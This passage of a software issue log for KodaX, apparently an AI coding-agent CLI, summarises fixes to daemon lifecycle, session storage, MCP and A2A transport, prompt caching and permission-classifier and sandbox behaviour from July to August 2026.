  enable and made inline close failures visible and retryable.

### 2026-08-10: Issue 290 resolved (v0.7.85 development)
- Preserved mixed-case custom provider aliases during dynamic model completion
  while retaining case-insensitive filtering and ranking.

### 2026-08-09: Issues 285 and 286 resolved (v0.7.85 development)
- Protected agent-home roots, Runtime control state, and sensitive files while
  preserving ordinary Agent definition and working-artifact mutations.
- Made Learned Skill binding traverse the real remote/local physical roots,
  preserve owning-store lifecycle mutations, cover `remote-hash:*`, and retain
  the deprecated public single-scope configuration spelling.

### 2026-08-05: Issue 281 resolved (v0.7.82)
- Reordered input admission around the authoritative Run and cached its minimal
  admitted Session context, eliminating canonical transcript reads from active
  interrupt/after-turn submission and daemon preflight.
- Preserved delayed after-turn launch, queue-time settings, Partner/unknown
  surface rejection, stale and interrupt-window responses, and exact-operation
  single-enqueue behavior; aligned daemon active phases with the SDK.

### 2026-08-05: Issue 280 resolved (v0.7.82)
- Fenced managed Provider recovery, continuation, and tool admission after an
  observed Run abort, and cooperatively converged Run-admitted Actor turns.
- Preserved trusted Stop/Abort causality before credential redaction so every
  terminal surface reports interrupted consistently without changing genuine
  completion or independent-failure races.

### 2026-08-05: Issue 279 resolved (v0.7.82)
- Added a lease-scoped Host Tool snapshot and composed it with the active MCP
  snapshot for unfiltered discovery; explicit server searches select only the
  matching source and report a missing source as an empty degraded snapshot.
- Preserved complete database discovery, model-facing Host Tool discovery, and
  bound Host Tool execution without leaking Host Tools across server filters.
- Added red/green regressions for database-only, Host-only, unfiltered, and
  missing-active-provider paths, plus uncapped legacy-provider discovery.

### 2026-08-04: Issue 275 resolved (v0.7.80)
- Kept ordinary search selectors, directory scopes, and Git reads on the
  deterministic read path while retaining credential and dynamic boundaries.
- Used trusted tool side-effect metadata for network reads and contained Agent
  tools, and adapted a truncated classifier retry from 256 to 1024 tokens.

### 2026-08-04: v0.7.80 hardening release
- The CLI honors `worker.configuredA2A` in `~/.kodax/config.json` (Worker-hosted
  embedded Runtime with the configured A2A plane inside the Worker owner) and
  sanitizes Worker-hosted run options exactly like daemon mode
  (`docs/KNOWN_ISSUES.md` Issue 243 follow-up).
- Managed AMA turns gain a 500-iteration per-invocation panic fuse with a
  structured `RunnerIterationLimitError` carrying the recovery transcript;
  idle-yield resumes reset the counter and the managed-task lifecycle stays
  unbounded.
- Managed-run repetition loops are prevented (bounded managed-run/runtime
  context projections, stall detection, verifier-recorder/LLM-judge
  convergence); parallel review and delegation guidance are restored and
  tightened.

### 2026-08-04: Issue 256 rescheduled to v0.7.84 (no longer blocks v0.7.79)
- Issue 256 was explicitly rescheduled from a v0.7.79 release blocker to a
  v0.7.84 resolution target. The identity-checked Windows snapshot mitigation
  remains the v0.7.79 behavior; spawn-time Job Object containment and a
  host-issued Worker owner lease are the v0.7.84 closure work.
- The v0.7.79 release gates in `docs/release.md` no longer require Issue 256 to
  be resolved before tagging.

### 2026-08-03: Issue 273 added and resolved (v0.7.79 development)
- Isolated the Runtime actor liveness test child from inherited Node proxy
  activation and routing variables while keeping strict stderr validation.
- Added a deterministic contaminated-parent regression and verified all 1465
  fast-suite tests.

### 2026-08-03: Issue 272 added and resolved (v0.7.79 development)
- Made MCP close surface every unverified descendant cleanup immediately and
  kept reopen blocked until a retry proves termination.
- Replaced production workspace-private Agent imports with public entrypoints
  and bounded runtime-bound daemon shutdown outcomes for concurrent readers.
- Completed the v0.7.79 changelog and SDK persistence notes, while retaining
  the exact-identity and indeterminate-commit fail-closed designs.

### 2026-08-03: Issue 271 added and resolved (v0.7.79 development)
- Bounded revision-fenced fork projection without touching ordinary Session
  load/resume/cache paths.
- Closed narrow Git short-cluster, first Windows snapshot, duplicated-copy
  comment, and production fault-injection hardening gaps.
- Documented intentional `sessions.load()` and classifier-decision contracts;
  rejected cache LRU and archived-filter findings that do not match runtime
  behavior.

### 2026-08-03: Issue 269 added (v0.7.79 development)
- Confirmed Node 20 POSIX cached-PID signaling cannot make the watchdog's
  identity check atomic with process-tree termination.
- Made expected-identity POSIX escalation fail closed and tracked a retained
  pidfd/kqueue/native-supervisor boundary as the required complete solution.

### 2026-08-03: Issue 268 added and resolved (v0.7.79 development)
- Made Auto[LLM] allow-by-default with only concrete credential/security-
  control access and concrete system destruction/resource exhaustion eligible
  for `ask`.
- Converted historical Tier 0 matches into classifier facts for Auto[LLM]
  while retaining the legacy deterministic gate for explicit Auto[Rules].
- Prevented the Ink REPL's cross-mode denial cache from overriding a later
  Auto[LLM] allow.
- Made a user's rejection call-local with explicit safer-alternative feedback;
  revised calls still receive a fresh, final classifier decision.

### 2026-08-03: Issue 267 added and resolved (v0.7.79 development)
- Completed daemon-serve process cleanup after host shutdown, made unresolved
  current-owner child trees fail closed, and explicitly exited the dedicated
  host only after graceful cleanup succeeded.
- Added real Run, MCP-child PID, public SDK stop, owner-file, and directory
  release regressions without weakening connected-client or active-work stop
  refusal.
- Added exact OS-process watchdog escalation for hung/asynchronously pending or
  synchronously blocked shutdown, and replacement-owner re-observation before
  reporting the profile's final state.

### 2026-08-02: Issue 259 added and resolved (v0.7.79 development)
- Deferred durable REPL Session creation until the first real prompt while
  preserving settings synchronization for existing and newly active Sessions.
- Reversibly archived 19 zero-message REPL records: 15 left by the 2026-08-01
  startup performance investigation, two created concurrently before the fix
  was built, and two older strict empty records.

### 2026-08-01: Issue 258 added and resolved (v0.7.79 development)
- Required all user-visible TodoList fields to follow the query's primary
  natural language in both the Worker plan contract and Todo mutation tools.
- Localized the deterministic Todo counter, transcript heading, and summary
  folds through the configured REPL locale.

### 2026-07-31: Issues 247 and 254 resolved after independent review
- Prevented the first v0.7.78 Session handoff from replaying a polluted
  historical branch, while preserving intentional repeated content.
- Strengthened locator authority with traversal-completeness checks and a
  cross-process topology epoch, and added the macOS-primary tiny-Session cold
  observation benchmark.

### 2026-07-31: Issue 253 added and resolved (v0.7.79 development)
- Split Actor admission fencing from progress/mailbox revisions and serialized
  only the short collaboration admission section, preserving parallel child
  execution while eliminating spurious strategy `revision_conflict` failures.

### 2026-07-31: Issues 248-252 added and resolved (v0.7.79 development)
- Unified collision-resistant Session identity generation across Agent and REPL.
- Distinguished standalone JavaScript children from KodaX self-entry, embedded
  Skill dispatch, configured-shell probes, and project-local LSP startup.
- Made programmable command imports Windows-safe and load failures observable
  without pre-judging Node, Bun, or loader TypeScript support.
- Aligned constructed-handler worker resolution with every published sidecar
  layout and verified a real Worker startup.
- Made final-waiter shell probe cancellation wait for bounded process cleanup,
  verify the root and every pre-snapshotted Windows descendant by creation
  identity, and fail closed when identity snapshots are unavailable.

### 2026-07-31: Issue 247 added and resolved
- Unified immutable Session capture, process-wide canonical path indexing,
  first-materialization single-flight, and pure read-only Runtime Session APIs
  remove repeated cold-read I/O without weakening fail-closed snapshot,
  cancellation, or revision-bound cursor semantics.

### 2026-07-31: Issue 241 resolved (v0.7.79 development)
- Assigned standalone process startup exclusively to the bootstrap while
  preserving direct Node CLI and daemon execution.
- Added a real compiled-artifact smoke gate that rejects duplicate A2A JSON
  documents.

### 2026-07-31: Issue 246 added and resolved (v0.7.79 development)
- Added a non-forgeable `runtimeEventCoalescing: 1` capability requirement and
  governed auto-start upgrade path for legacy daemon replacement.
- Enforced the 8KiB accumulated merge bound before concatenation and corrected
  the ACP cancellation fixture to settle through real executor interruption.

### 2026-07-31: Issue 245 added and resolved (v0.7.79 development)
- Prepared a protected content-addressed Windows runner outside private global
  npm paths, propagated it to every ASRT session, and used its directory for
  readiness and initialization child processes.
- Added complete account-state validation, bounded coded WFP diagnostics, and
  regressions for the reported `CreateProcessWithLogonW` access-denied case.

### 2026-07-31: Issue 244 added and resolved (v0.7.79 development)
- Coalesced compatible Runtime streaming fragments before sequence allocation
  at 50ms/8KiB, limited progress to first-plus-latest 20Hz delivery, and
  preserved strict structural flush boundaries.
- Committed contiguous sequence ranges and same-Run JSONL batches atomically,
  with cross-Runtime retry ordering, partial-write repair, fail-closed
  indeterminate commits, and post-commit failure isolation.
- Added long-stream, tool identity, reconnect/watermark, progress, boundary,
  persistence-failure, and lock-cleanup regression coverage.

### 2026-07-30: Issue 242 resolved (v0.7.79 development)
- Replaced automatic provider/model setup without a credential with a
  read-only Windows/macOS/Linux environment-variable guide and an explicit
  close-and-reopen-terminal boundary.
- Kept API-key values outside KodaX, avoided setup-file initialization on the
  guidance path, and preserved explicit setup plus automatic metadata setup
  when a supported credential already exists.

### 2026-07-30: Issue 241 added
- Confirmed that Bun-compiled standalone binaries invoke the CLI entry twice,
  duplicating both read-only output and mutating/interactive command handling.
- Traced the regression to the v0.7.72 bootstrap entry plus the importable
  CLI bundle's direct-entry guard. Node/npm execution remains single-shot.

### 2026-07-30: Issue 240 resolved
- Separated managed finalization from executor termination, added durable
  stage/subtask and fail-closed Stop outcome status, and bounded extension
  `turn:complete` finalizers. Latched terminal callbacks and progress barriers
  preserve completion/Stop event order across late callbacks and recovery.
- Added a dedicated read-only, timeout/cancel-aware Runtime Session diagnostic
  boundary and aligned its strict daemon schema with embedded behavior without
  consuming transcript-page cache capacity. The final review also made owner
  and Stop errors independently reportable, preserved client/daemon version
  skew, and enforced the deadline while owner liveness is unresponsive.
- Persisted a latched executor terminal synchronously during Runtime close
  before releasing the owner-liveness endpoint.
- Corrected successful snapshot clearing of stale crash metadata without
  regressing partial or cross-instance Session writers.

### 2026-07-30: Issue 239 resolved
- Made archive/unarchive fail closed when a destination contains an orphan
  modern or legacy sidecar, preserving every source and destination file.

### 2026-07-30: Issue 238 resolved
- Restored append-order transcript recovery with private adjacency anchors,
  stable parent-aware legacy fallback, full-record preservation, and locked
  main/sidecar snapshot reads.
- Preserved retained-message logical/source identity across compaction without
  adding public timestamp or sequence fields.
- Added storage, public SDK, Runtime paging, and provenance regressions for the
  observed and adversarial edge cases.

### 2026-07-29: Issue 237 resolved (v0.7.78 development)
- The authorized F263 `.3` safety panel found no credible high-severity harm and
  no negative project canary, but only 3/9 positive canaries survived production
  validation even though all 9 raw decisions selected `project_canary`.
- Blind review identified one systematic cross-provider mismatch: six
  human-readable Skill names violated an undocumented production slug invariant.
- Added the existing slug pattern and length bound to the production prompt and
  schema without weakening validation, changing policy, or rewriting output.
- Stopped F263 downstream and the F277 panel; fresh `.4` revisions bind the
  corrected bytes to one new exact candidate instead of shopping old evidence.

### 2026-07-29: Issue 236 resolved (v0.7.78 development)
- The paid F263 validity pilot stopped expansion after 3/4 malformed production
  results and 0/2 positive `project_canary` decisions.
- The failure was reviewed blind before reveal and preserved outside the
  repository under the frozen `f263-v0.7.78.2` raw root.
- Required the two top-level carriers and documented the governed approval
  invariant without changing the strict normalizer or Skill admission policy.
- Focused regression and zero-call manifest suites pass. A new exact-candidate
  `.3` pilot remains a release gate; no malformed output is silently accepted.

### 2026-07-29: Issue 235 resolved (v0.7.78 development)
- Replaced absent/stale semantic release gates with frozen, resumable F263 and
  F277 current-policy runners.
- Kept production semantics authoritative: gates consume exact production bytes
  and fail closed on drift instead of changing implementation to satisfy an old
  expectation.
- Added explicit generation and owner-authorization fences; default test runs
  remain zero-cost.

### 2026-07-29: Issue 234 resolved (v0.7.78 development)
- Replaced a Windows-only standalone sandbox environment assertion with exact
  platform-specific transport checks.
- Preserved production environment and containment behavior; the defect was in
  the release gate, not the broker implementation.

### 2026-07-29: Issue 233 resolved (v0.7.78 development)
- Delayed learned Skill trust until all three exact-revision canary outcomes
  settle with at least one independently verified success.
- Revalidated revision and fingerprint inside the invocation mutation so a
  two-lock race cannot attribute stale bytes to the current artifact.
- Replaced stale one-success integration expectations instead of weakening the
  FEATURE_263 lifecycle to satisfy old gates.

### 2026-07-29: Issue 232 resolved (v0.7.78 development)
- Denied workspace-shell reads from sensitive home credential paths and
  prevented home-local `PATH` grants from reopening those paths.
- Protected custom agent homes and used Windows per-exec denies to avoid
  long-lived ACL initialization timeouts.
- Preserved ordinary reads, workspace/temp writes, bootstrap execution, and
  the existing network policy.

### 2026-07-29: Issue 231 resolved (v0.7.78 development)
- Preserved an explicit host-bound `memory_intent` through later root
  cancellation without admitting observations or lessons from the cancelled
  task.
- Kept foreground cancellation non-blocking after durable review enqueue; a
  same-process drain is best effort and a later run recovers persisted work.

### 2026-07-29: Issue 230 resolved (v0.7.78 development)
- Added Runtime-identity IPC liveness for durable Actor owners, so PID reuse
  cannot indefinitely pin crashed ownership while legacy snapshots remain
  fail-closed.

### 2026-07-29: Issue 229 resolved (v0.7.78 development)
- Prevented the built-in A2A HTTP listener from returning endpoints that
  Fetch-compatible clients reject before connecting.
- Explicit blocked ports now fail clearly, while ephemeral allocation retries
  without changing A2A task or transport semantics.

### 2026-07-29: Issue 228 resolved (v0.7.78 development)
- Required Auto guardrail v4 during daemon auto-start and corrected embedded,
  Worker, and daemon metadata to report non-persistent classifier fallback.
- Added exact v3 replacement and capability-parity regressions.

### 2026-07-29: Issue 227 resolved (v0.7.78 development)
- Completed the root MemorySession and durable review loop in both SA and AMA.
- Added semantic `memory_intent` capture with current-user-turn quote binding,
  auditable evidence, one-shot idempotency, and truthful lifecycle wording.

### 2026-07-29: Issue 226 resolved (v0.7.78 development)
- Applied Edit/Plan policy before client broker escalation so already-allowed
  calls no longer become permission work.
- Allowed the outer `skill` loading tool in Plan mode while preserving
  downstream action-specific permission checks, and disabled inline dynamic
  commands unless the live mode is non-Plan and the Runtime host supplies a
  mediated executor.

### 2026-07-29: Issue 225 resolved (v0.7.78 development)
- Removed two stale release-gate assumptions without changing production:
  pre-aborted Bash calls remain unable to spawn, while the cleanup rejection
  test now aborts an already-started bounded command.
- Kept invalid explicit-home integration provenance truthful as `source:user`
  while preserving degraded safe-empty behavior.

### 2026-07-28: Issue 223 resolved (v0.7.78 development)
- Retried transient Auto[LLM] classifier failures once and added structured
  prompt-size, phase, and TTFT diagnostics to Runtime permission events.
- Replaced hard classifier stops and silent rules widening with user
  confirmation plus an Accept-edits failure fallback.
- Routed exact user-authorized workspace mutations through a one-shot ASRT
  sandbox admission before allowing ordinary shell copy/move/delete operations;
  fixed Windows mutation-switch parsing, bounded current intent, enforced
  provider-independent deadlines, and surfaced/rechecked missing ASRT setup.

### 2026-07-28: Issue 222 resolved (v0.7.78 development)
- Isolated invalid optional MCP, A2A, and Extension configuration from core
  daemon readiness while preserving last-known-good state and source bytes.
- Added structured domain health, explicit-home consistency, independent CLI
  validation, legacy-source hot recovery, continuously bounded bootstrap logs,
  a versioned Runtime capability, manual guidance, and source/real-process
  regression coverage.

### 2026-07-28: Issue 221 resolved (v0.7.78 development)
- Closed FEATURE_276 review gaps in first-run gating, truly read-only help,
  split-config validation, concurrent migration/provider writes, and custom
  `KODAX_HOME` template paths.
- Added real built-process setup coverage plus schema, concurrency, EOF, help,
  template, and self-knowledge regressions.

### 2026-07-28: Issue 220 resolved (v0.7.77 development)
- Routed fullscreen Ink integration events through the existing two-second
  transient toast instead of writing directly over the terminal footer.
- Preserved classic and non-interactive `[integrations]` logging when no Ink
  notice subscriber is mounted.

### 2026-07-27: Issue 217 resolved (v0.7.77 development)
- Separated generated ACP conversation IDs from native Codex/Gemini resume IDs;
  first turns are fresh and only CLI-reported IDs can be resumed.
- Removed the global stateless ACP session, released one-shot mappings, and
  made non-zero CLI exits reject through pseudo-ACP and `AcpClient`.
- Serialized first connection initialization, rejected overlapping prompts for
  one explicit conversation, and fail-closed normalized CLI failure events.

### 2026-07-27: Issue 216 resolved (v0.7.77 development)
- Preserved official Codex CLI cache read/write and Gemini CLI cache-read usage
  through CLI events, pseudo-ACP, normalized usage, and Runtime diagnostics.
- Preserved explicit zero while leaving unreported or invalid counters absent;
  input totals remain upstream totals rather than double-counting cache fields.

### 2026-07-27: Issue 215 resolved (v0.7.77 development)
- Added hashed logical-context prompt-cache affinity across AMA, SA, retries,
  fallback, compaction, restored Sessions, and recursive root/child execution.
- Enabled only verified Kimi Code, public Kimi, official OpenAI, and explicit
  custom Provider opt-ins; strict compatible gateways remain unchanged.

### 2026-07-27: Issue 214 review hardening resolved (v0.7.77 development)
- Denied credentials for all registered Providers, preserved Session shell
  inheritance through explicit Run `undefined`, rebuilt current Registry
  variables without stale daemon expansion, and corrected PowerShell argv.
- Added pre-probe execution-control filtering, deny-precedence coverage,
  Git Bash hint isolation, waiter-counted probe cancellation, and a targeted
  Windows CI gate.

### 2026-07-26: Issue 214 initial implementation (v0.7.77 development)
- Added a strict Session/Run shell contract with cwd-specific two-stage
  environment resolution, pre/post credential filtering, bounded cache
  refresh, explicit interpreter execution, child/evaluator propagation, and
  interpreter-bound permission grants.
- Preserved the unconfigured legacy path and made configured-shell failures
  visible instead of silently reinterpreting commands.

### 2026-07-26: Issue 214 added
- Confirmed daemon shell execution couples per-run cwd to a stale startup
  environment, implicit interpreter, and unfiltered process credentials.

### 2026-07-26: Issue 213 resolved (v0.7.77 repack)
- Rebuilt the v0.7.77 archive from clean commit `3363f1cf`, verified its
  request-only suffix implementation, and added native/legacy automatic-
  compaction regressions.

### 2026-07-26: Issue 213 added
- Confirmed the supplied v0.7.77 archive predates the request-only AMA
  managed-context implementation even though its package version is current.

### 2026-07-26: Issue 212 resolved (v0.7.77 development)
- Repaired child-evidence sanitization and made interrupt-batch validation
  non-destructive and all-or-nothing.
- Aligned memory governance hashing, terminal events, live-turn status, and the
  pattern-disposition Schema with their production contracts.

### 2026-07-26: Issue 211 resolved (v0.7.77 development)
- Removed Session scratch paths from the AMA stable System prompt and moved
  all volatile managed-run facts to the existing request-only Provider suffix.
- Added two-new-Session prefix stability, suffix diagnostics/context-budget,
  Actor refresh, and exact Qwen cache-creation usage regressions.

### 2026-07-26: Issue 210 resolved (v0.7.77 development)
- Completed logical root/child identity on diagnostic payloads without
  weakening Session/Agent isolation.
- Added inline/daemon latest provider-cache lookup and reconnect recovery.

### 2026-07-26: Issue 209 resolved (v0.7.77 development)
- Made root/child cache and budget diagnostics logical-identity aware,
  Provider-wire accurate, compaction-complete, prompt-free, and fail-open.
- Preserved recursive Actor children while restoring specialist contracts,
  closing descendant tool/provider ceiling gaps, and hiding unbound
  collaboration/Workflow surfaces from actorless leaves.

### 2026-07-26: Issue 208 resolved (v0.7.77 release candidate)
- Restored absolute managed Runner and ordinary coding bounds for repeated
  active-Run lifecycle continuations while preserving one final generation for
  accepted input.
- Expanded governed-memory prompt-safety matching and documented the existing
  prompt-cache diagnostics gate.

### 2026-07-25: Issue 207 resolved (v0.7.77 release candidate)
- Runtime run admission now resolves a provider-only selection to that
  provider's static default model before Auto LLM preflight and launch.
- Explicit model precedence and fail-fast behavior for providers with no
  resolvable default remain unchanged.

### 2026-07-23: Issue 204 resolved (v0.7.74)
- Auto renders the configured/observed LLM or rules engine without a transient
  bare state.
- Per-Session Runtime setting writes are serialized so rapid mode cycling is
  last-action-wins while sticky rules fallback remains explicit.

### 2026-07-23: Issue 105 resolved (v0.7.74)
- Made all `-c` entry paths skip empty placeholder sessions and scan beyond the
  legacy ten-session list cap.
- Restored resume loading in the classic REPL startup path.

### 2026-07-23: Issues 202-203 resolved (v0.7.74)
- Kept canonical compaction checkpoints, first-kept pointers, and post-compact
  attachments on one active lineage path while retaining legacy checkpoint
  compatibility.
- Escalated PowerShell bracket wildcards on path parameters without treating
  bracket-bearing `LiteralPath` filenames as dynamic.

### 2026-07-23: Issues 200-201 resolved (v0.7.74)
- Made root completion delivery explicitly recoverable and legacy-safe through
  persisted pending-delivery IDs, post-commit acknowledgements, and scoped
  queue deduplication across hard restart and soft Runtime rebuild.
- Restricted model waits to mailbox/user activity, kept system reminders from
  ending waits, and corrected Workflow progress guidance.

### 2026-07-22: Issue 198 resolved (v0.7.74)
- Unified SA/AMA durable-compaction and history-tool binding, made the tool pair
  visibility atomic, and closed default AMA's advertised-but-unavailable path.
- Made persistent child compaction inherit policy, retain context-scoped
  telemetry, and archive/search only a separately minted hidden child lineage.

### 2026-07-22: Issue 199 resolved (v0.7.74)
- Closed interrupt admission at managed completion and ordinary completion/error
  callbacks as well as external abort, while releasing abort listeners on every
  Runtime-owned terminal path.
- Terminalized synchronous coding and managed-task launch failures without
  changing the caller-visible `runs.start()` rejection.
- Kept Sidecar observer failures on the diagnostic channel so they cannot close
  a still-consumable interrupt window, with deterministic Runtime and bridge
  regression coverage.

### 2026-07-22: Issues 195-197 added and resolved (v0.7.74)
- Bypassed the LLM for exact safe reads while moving sensitive paths and
  environment disclosure ahead of classifier decisions; the post-resolution
  closure covers bare/Git-object operands and analyzer-less SDK callers.
- Added grep source paging and independent attention admission without
  restoring the Issue 158 universal truncation behavior; all production entry
  paths now use the owner, physical and attention ledgers are separate, and
  persistence failure preserves physically admissible evidence.
- Recognized current user-shaped compaction checkpoints at round exit and
  removed duplicate query/final appends.

### 2026-07-22: Issues 192/194 post-implementation review closure
- Moved terminal Actor receipts behind transcript/session commit, filtered
  acknowledged direct-child event replay, and aligned repeated persisted text
  to the latest canonical suffix.
- Required emergency compaction fallback to reduce tokens and restore physical
  validity before emitting successful compatibility events.
- Synchronized canonical config templates, `kodax_manual`, and current-state
  compaction documentation.

### 2026-07-22: Issue 194 added and resolved (v0.7.74)
- Recorded the local-specialist dispatch contract break, progress-wait model
  amplification, duplicate terminal delivery, non-idempotent resumed tool
  history, ambiguous guardrail denial, and missing tool-result timestamp.
- Resolved catalog selection, terminal-only waiting, durable turn-ID
  acknowledgement, canonical tool-ID resume repair, denial diagnostics, and
  result timestamping; verified 2,299 tests plus the reported real session.

### 2026-07-21: Issue 193 added and resolved (v0.7.73 development)
- Added the versioned Runtime/daemon interrupt-input contract, reused the
  canonical Actor queue for same-Run FIFO safe-boundary delivery, exposed
  queued/delivered status and ordered batch events, and prevented terminal or
  restarted Runs from leaking undelivered input.

### 2026-07-21: Issue 192 added and resolved (v0.7.74)
- Recorded and fixed the large-compaction policy/coverage defect, root/child
  event ambiguity, and unbounded observation transport through FEATURE_272.

### 2026-07-20: Issue 190 added and resolved (v0.7.73)
- Made matcherless legacy grants non-authorizing while retaining management
  compatibility, kept the bounded all-action classifier projection, and added
  escaped-JSON credential redaction.

### 2026-07-20: Issue 189 added and resolved (v0.7.73)
- Unified native reasoning controls, synchronized environment-backed Auto
  settings into Runtime, preserved persisted engine choices, made sidecar
  `none` capability-aware, fixed Qwen hybrid thinking disable requests, and
  serialized parallel confirmation dialogs.

### 2026-07-20: Issue 188 added and resolved (v0.7.73)
- Replaced raw assistant tool arguments and results with bounded semantic
  summaries/status metadata, added fail-closed constructed/extension/MCP
  projection contracts and auditable exemptions, anchored both genuine
  user-intent boundaries under byte pressure, and made first-run provider
  readiness observe the hydrated Runtime environment.

### 2026-07-19: Issue 187 added and resolved (Unreleased)
- Closed the shared-daemon Auto permission owner, safe old-daemon upgrade,
  Windows/Tier-0 path, bounded preview, and 0.7.x SDK compatibility gaps.
- Post-review closure restricted path grants to known file tools, preserved
  POSIX backslashes, rejected dynamic PowerShell persistent grants, aligned
  concrete `toolInput` across embedded/daemon SDKs, preserved embedded host
  policy hooks, committed rewritten calls before execution in both Runner
  paths, derived trusted previews from concrete input, narrowed legacy scope
  responses to Runtime-issued matchers, and propagated blocked calls through
  Runner audit.

### 2026-07-19: Issue 186 added and resolved (v0.7.72)
- Added an awaitable daemon subscription readiness boundary so a second client
  cannot outrun installation of a permission/event listener.

### 2026-07-19: Issue 185 added
- Deferred F266 learning-lock crash recovery hardening; rejected a blanket
  30-second acquisition timeout in favor of a future owner-aware atomic claim.

### 2026-07-19: Issue 184 added
- Deferred sed effect-aware permission classification to avoid shipping a
  blanket write classification that would regress legitimate read-only use.

### 2026-07-18: Issue 183 added and resolved (v0.7.72-hotfix.0)
- Unified CLI and SDK daemon startup ownership, reclaimed only the current
  failed/cancelled candidate process tree, and added a test-only worker-death
  shutdown fallback without changing persistent production daemon semantics.

### 2026-07-18: Issue 182 added and resolved (v0.7.72-hotfix.0)
- Retried bounded Windows sharing-denial errors as lifecycle-lock contention;
  unrelated filesystem errors remain fail-fast.

### 2026-07-18: Issue 181 added and resolved (v0.7.72-hotfix.0)
- Aligned the stale default MiniMax media-capability assertion with the current
  image-capable MiniMax M3 provider default.

### 2026-07-18: Issues 179-180 added and resolved (v0.7.72-hotfix.0)
- Increased Auto[LLM]'s default classifier budget to 20 seconds, removed
  pure readonly invocations from the classifier path, retained classification
  for semantic index refresh, and exposed SDK/daemon overrides.
- Unified queued input on the session-root Actor scope and made `wait_agent`
  plus idle-yield wake lossless without canceling the whole run. SA compatibility,
  single-session SDK auto-binding, explicit concurrent-session routing, and
  ambiguity rejection are covered without reintroducing a second control plane.

### 2026-07-18: Issue 178 added and resolved (v0.7.72-hotfix.0)
- Released stdin ownership on bare-resume cancellation so PowerShell regains
  its prompt without a follow-up keypress; the selected-session handoff remains
  unchanged.

### 2026-07-18: Issue 177 added and resolved (v0.7.72)
- Promoted current Actor capacity to a shared authoritative first-section
  prompt contract for both full and fallback Worker paths, with a passing
  fresh five-track follow-up pilot.

### 2026-07-18: Issues 175-176 added and resolved (v0.7.72)
- Closed the Actor start/interrupt cancellation gap, terminal no-op writes,
  closed mailbox semantics, and daemon Actor capability negotiation.
- Closed Learning lost-wakeup, disconnect waiter cleanup, and transient
  principal facade retention without changing durable cursor identity.

### 2026-07-18: Issue 174 added and resolved (v0.7.72-hotfix.0)
- Bound the searchable `-r` picker to the real process terminal streams, kept
  it alive by owning an unreferenced stdin handle, restored Ctrl+C cancellation,
  separated explicit cancel from unexpected exit, and added a clear
  non-interactive error path.
- Kept the selected picker visible while the full CLI preloads, then transferred
  stdin liveness into the REPL without a transition gap; preload failures clean
  up and preserve the original error.

### 2026-07-18: Issue 172 resolved after production-path closure (v0.7.72-hotfix.0)
- Forwarded guardrails through managed Runner, authorized exact concrete bridge
  calls with one-shot receipts, completed execution-cwd/path-role handling,
  preserved legacy daemon preview input compatibility, and verified the full
  Runtime SDK suite plus publish build.

### 2026-07-18: Issue 172 reopened
- Production review found that managed-task did not forward Runtime guardrails,
  `tool_call` classified only its wrapper, and two command-path forms still
  lost deterministic boundary signals. The issue remains open until the final
  concrete-call authorization path and compatibility regressions are verified.

### 2026-07-17: Issue 172 added and resolved (v0.7.72-hotfix.0)
- Installed and Session-scoped the real auto-mode guardrail in daemon Runtime
  runs, limited the shared permission broker to explicit escalations, separated
  project boundaries from execution cwd, and bounded permission transport data.

### 2026-07-16: Issue 168 added and resolved (v0.7.71)
- Closed A2A executor shutdown/durability, daemon ownership/readiness,
  extension/artifact policy, inbound admission/replay/close/auth/media, and SSE
  resource-boundary gaps found by the final cross-chain review.

### 2026-07-16: Issue 167 added and resolved (v0.7.71)
- Closed A2A OAuth validation/redaction gaps and made config-owned hot
  activation persistence-first, ownership-aware, and revision-conditional.

### 2026-07-15: Issue 164 added and resolved (v0.7.70)
- Added cost-admitted, lossless zero-match MCP recovery and compact CJK query
  segmentation without changing successful lexical-search behavior.

### 2026-07-15: Issue 163 added and resolved (v0.7.70)
- Closed A2A endpoint trust, read-boundary, task continuation/retention,
  artifact, cleanup, redaction, version, and stream-interoperability gaps while
  retaining the existing lightweight Runtime and file-store architecture.

### 2026-07-15: Issue 162 added and resolved (v0.7.70)
- Restored hosted Runtime provider/model precedence for `a2a serve`, admitted
  Markdown Agent providers, and made root/subcommand option ownership and
  command termination explicit.

### 2026-07-15: Issue 161 added and resolved (v0.7.70)
- Closed MCP result-capacity, ranking, pagination integrity, cache recovery,
  cache-persistence truth, and provider-data trust-label gaps found in review.

### 2026-07-15: Issue 160 added and resolved (v0.7.70)
- Added reverse-bridge draining and daemon-owned Workflow/External Agent
  blockers to the atomic rollback revision so shutdown cannot abandon live
  background work or mutate transient credential/Host Tool state.

### 2026-07-15: Resolved issues older than 30 days archived
- Moved 40 resolved issues to `ISSUES_ARCHIVED.md`; all open and recent issues remain active.

### 2026-07-15: Issue 158 reopened review findings resolved (v0.7.69)
- Closed trusted-marker, recovery-transcript, observer-ordering, child-capacity,
  bounded-acquisition, Bash memory/ANSI, public-API, and artifact-lifecycle gaps
  found during implementation review.

### 2026-07-14: Issue 158 added and initially resolved (v0.7.69)
- Replaced transparent post-hoc lossy compression with complete collection and
  one aggregate next-request capacity decision.
- Removed default semantic Bash filters and hidden fixed caps, added exact
  recovery coordinates and incomplete-source markers, and corrected cache-token
  cost accounting.
- Replaced default destructive history microcompaction/static percentage
  targeting with physical-capacity, summary-first compaction and typed failure
  that preserves canonical history.
- Added regression coverage and a corrective ADR/feature/test-guide record.

### 2026-07-14: Issues 155 and 156 added and resolved (v0.7.69)
- Unified the resume picker with the owned TUI input lifecycle.
- Replaced repeated full-transcript pagination with one bounded, concurrent
  metadata-head scan while preserving legacy project aliases.

### 2026-07-11: Issue 151 added and resolved (v0.7.67)
- Distinguished Codex-owned MCP Node processes from KodaX test residues by
  command line, parent PID, and start time.
- Added explicit Runtime daemon shutdown to the config suite and parent-death
  watchdogs to long-running process fixtures.
- Verified the corrected suite leaves no new Node PID and removed five verified
  orphaned KodaX test processes without touching Codex MCP servers.

### 2026-07-11: Issue 150 added and resolved (v0.7.67)
- Withdrew the initial GitHub release/tag before npm publication.
- Restored restricted-script `phase` / external `target` forwarding.
- Made executor-plane close terminal and waiter-safe.
- Hardened scoped-review schemas, Feature 259 baseline reconstruction, and
  best-effort local ledger mirroring.
- Added focused regression tests and prepared a rebuilt v0.7.67 release.

### 2026-07-11: Issue 149 added and resolved (v0.7.67)

- Isolated both ACP test harnesses from real user session and Runtime storage.
- Delayed ACP persistence until the first valid prompt and added reversible,
  preview-first cleanup for the narrow legacy placeholder shape.
- Added searchable session resume plus SDK/Daemon surface and cursor pagination.

### 2026-07-10: Issue 147 added and resolved (v0.7.66)

- GitHub Release archive 现在携带 provider metadata 与全部 Worker sidecar。
- 新增 workflow YAML 回归测试，并在 sidecar 缺失时让发布任务 fail closed。

